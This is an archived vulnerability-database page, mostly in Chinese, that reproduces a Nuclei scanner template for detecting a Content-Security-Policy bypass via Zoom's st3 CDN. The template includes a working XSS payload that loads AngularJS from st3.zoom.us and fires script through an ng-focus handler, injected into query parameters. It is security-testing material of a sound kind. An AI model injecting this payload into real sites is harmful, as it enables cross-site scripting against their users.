---
title: 'zoom-st3-csp-bypass: Content-Security-Policy Bypass - Zoom ST3'
cve: ''
severity: 中危
type: ''
vendor: ''
product: zoom
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/zoom-st3-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/Gazo5Xxy-ldS0nsFSTXoaIuiqVQafewAs_1JPuEKbSmSnYUiFHPFzlwYwQWcDrbRTtAxZ7bk6sIKu3dmfG8ptQvDQUJyv9WhpGdzR5c5Y3rfwg
references:
- https://s4e.io/tools/zoom-st3-content-security-policy-bypass-scanner
- https://devforum.zoom.us/t/what-is-an-appropiate-content-security-policy-csp-for-embedding-an-application-on-the-zoom-client/73158
- https://devforum.zoom.us/t/content-securty-policy/5945
---

# zoom-st3-csp-bypass: Content-Security-Policy Bypass - Zoom ST3

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Gazo5Xxy-ldS0nsFSTXoaIuiqVQafewAs_1JPuEKbSmSnYUiFHPFzlwYwQWcDrbRTtAxZ7bk6sIKu3dmfG8ptQvDQUJyv9WhpGdzR5c5Y3rfwg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：zoom
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: zoom-st3-csp-bypass

info:
  name: Content-Security-Policy Bypass - Zoom ST3
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,zoom-st3,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "zoom.us"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: zoom_st3_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://st3.zoom.us/static/6.2.7600/js/lib/angular.min.js"></script><div ng-app><input autofocus ng-focus="window=$event.target.ownerDocument.defaultView;window.alert(window.origin);">'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "zoom_st3_csp_xss == true"
# digest: 4b0a00483046022100c51d00d7a0872c3c1106caf2d3ad6425a99f96bab928b8d19ba5cc316476190d022100d75fe20ea38d16cce230f833a7ffd8090bc571e7e1b5a0c439e993a4629a51c5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_zoom-st3-csp-bypass-content-security-policy-bypass-zoom-st3.yaml`](../../pocs/2025/2025_zoom-st3-csp-bypass-content-security-policy-bypass-zoom-st3.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/zoom-st3-csp-bypass.yaml
- https://s4e.io/tools/zoom-st3-content-security-policy-bypass-scanner
- https://devforum.zoom.us/t/what-is-an-appropiate-content-security-policy-csp-for-embedding-an-application-on-the-zoom-client/73158
- https://devforum.zoom.us/t/content-securty-policy/5945
